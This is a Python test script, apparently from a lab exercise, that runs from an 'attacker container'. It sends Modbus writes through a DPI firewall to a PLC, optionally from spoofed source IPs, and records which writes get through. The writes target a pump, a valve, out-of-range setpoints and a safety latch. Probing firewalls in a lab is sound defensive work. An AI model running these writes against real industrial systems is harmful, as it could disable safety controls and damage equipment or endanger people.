#!/usr/bin/env python3
"""Phase 2.2 helper - runs INSIDE the attacker container.
Send a battery of write requests THROUGH the DPI firewall, optionally
source-bound to a spoofed IP. isError=True => firewall (or PLC) rejected it;
isError=False => forwarded and accepted (the register write went through).
Usage: dpi_probe.py <src_ip> <target_ip>
Prints CSV rows: case,fc,isError,detail
"""
import sys
from pymodbus.client import ModbusTcpClient

src, target = sys.argv[1], sys.argv[2]


def mk():
    kw = dict(port=502, timeout=3, retries=0)
    if src != "self":
        kw["source_address"] = (src, 0)
    c = ModbusTcpClient(target, **kw)
    c.connect()
    return c


def row(case, fc, r):
    try:
        err = r.isError()
    except Exception:
        err = True
    print(f"{case},FC{fc},{int(bool(err))},{type(r).__name__}")


CASES = [
    ("fc6_pump_on",        6,  lambda c: c.write_register(1, 1)),
    ("fc6_valve_open",     6,  lambda c: c.write_register(2, 1)),
    ("fc6_setpoint_70_ok", 6,  lambda c: c.write_register(3, 70)),
    ("fc6_setpoint_9999_oor", 6, lambda c: c.write_register(3, 9999)),
    ("fc6_safety_latch",   6,  lambda c: c.write_register(4, 1)),
    ("fc16_setpoint_70_ok",16, lambda c: c.write_registers(3, [70])),
    ("fc16_setpoint_9999_oor", 16, lambda c: c.write_registers(3, [9999])),
    ("fc16_pump_on",       16, lambda c: c.write_registers(1, [1])),
    ("fc16_safety_latch",  16, lambda c: c.write_registers(4, [1])),
    ("fc16_heartbeat_ro",  16, lambda c: c.write_registers(5, [100])),
    ("fc23_setpoint_9999_oor", 23, lambda c: c.readwrite_registers(read_address=0, read_count=1, address=3, values=[9999])),
    ("fc23_safety_latch",  23, lambda c: c.readwrite_registers(read_address=0, read_count=1, address=4, values=[1])),
    ("fc5_coil_pump",      5,  lambda c: c.write_coil(1, True)),
    ("fc15_coils",         15, lambda c: c.write_coils(1, [True, True])),
]

for case, fc, fn in CASES:
    c = mk()
    try:
        r = fn(c)
        row(case, fc, r)
    except Exception as e:
        print(f"{case},FC{fc},1,EXC:{type(e).__name__}")
    finally:
        c.close()
